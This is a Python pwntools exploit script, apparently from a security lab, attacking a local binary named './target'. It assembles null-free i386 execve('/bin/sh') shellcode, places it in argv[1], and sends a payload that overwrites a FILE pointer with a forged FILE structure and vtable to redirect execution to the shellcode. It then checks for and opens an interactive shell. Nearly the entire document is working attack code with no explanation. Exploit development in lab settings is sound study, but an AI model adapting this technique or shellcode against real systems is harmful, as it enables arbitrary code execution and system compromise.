#!/usr/bin/env python3
from pwn import *

# Configuration
context.arch = 'i386'
context.log_level = 'info'

# Null-free shellcode from lab3
shellcode = asm('''
    /* execve(path='/bin///sh', argv=['sh'], envp=0) */
    /* push '/bin///sh\x00' */
    push 0x68
    push 0x732f2f2f
    push 0x6e69622f
    mov ebx, esp
    /* push argument array ['sh\x00'] */
    /* push 'sh\x00\x00' */
    push 0x1010101
    xor dword ptr [esp], 0x1016972
    xor ecx, ecx
    push ecx /* null terminate */
    push 4
    pop ecx
    add ecx, esp
    push ecx /* 'sh\x00' */
    mov ecx, esp
    xor edx, edx
    /* call execve() */
    push 0x4b /* 0xb */
    pop eax
    xor eax, 0x40
    int 0x80
''')

print(f"[*] Shellcode length: {len(shellcode)}")
print(f"[*] Shellcode: {shellcode.hex()}")

# Found buffer address from previous debug: 0xffffdbb8
buffer_addr = 0xffffdbb8

print(f"[*] Using buffer address: {hex(buffer_addr)}")

# Put shellcode in argv[1] instead of program name to avoid null byte issues
argv_with_shellcode = ['./target', shellcode]

# Estimate argv[1] address - typically right after argv[0] in memory
# argv[0] = "./target" = 8 bytes + null = 9 bytes aligned to 4 = 12 bytes
# argv[1] starts around 12 bytes after argv[0]
argv1_addr = 0xffffdfff - len(shellcode) - 50  # Conservative estimate

print(f"[*] Estimated argv[1] shellcode at: {hex(argv1_addr)}")

# Create process with shellcode in argv[1]
p = process(argv_with_shellcode, env={})

# Create fake FILE structure at the beginning of buffer
fake_file = b'A' * 0x94  # Padding to vtable offset (0x94)
fake_file += p32(buffer_addr + 0x100)  # Point vtable to later in buffer

# Create fake vtable after the fake FILE structure
fake_vtable = b'B' * 0x1c  # Padding to __xsputn offset (0x1c)
fake_vtable += p32(argv1_addr)  # Jump to shellcode in argv[1]

# Build payload
payload = fake_file + fake_vtable  # Fake structures
payload = payload.ljust(0x104, b'C')  # Pad to st.fp offset
payload += p32(buffer_addr)  # Overwrite st.fp to point to our fake FILE

print(f"[*] Payload length: {len(payload)}")
print(f"[*] Fake FILE at: {hex(buffer_addr)}")
print(f"[*] Fake vtable at: {hex(buffer_addr + 0x100)}")
print(f"[*] Jump target: {hex(argv1_addr)} (argv[1] shellcode)")

try:
    p.sendline(payload)
    print("[*] Payload sent, checking for shell...")

    # Test if we got a shell
    try:
        p.sendline(b'echo SUCCESS')
        response = p.recv(timeout=2)
        if b'SUCCESS' in response:
            print("[+] Shell obtained!")
            p.interactive()
        else:
            print(f"[-] No shell, got: {response}")
    except:
        print("[-] No response - likely crashed")

except Exception as e:
    print(f"[*] Exception: {e}")

p.poll()
if p.returncode:
    print(f"[*] Process exited with code: {p.returncode}")

p.close()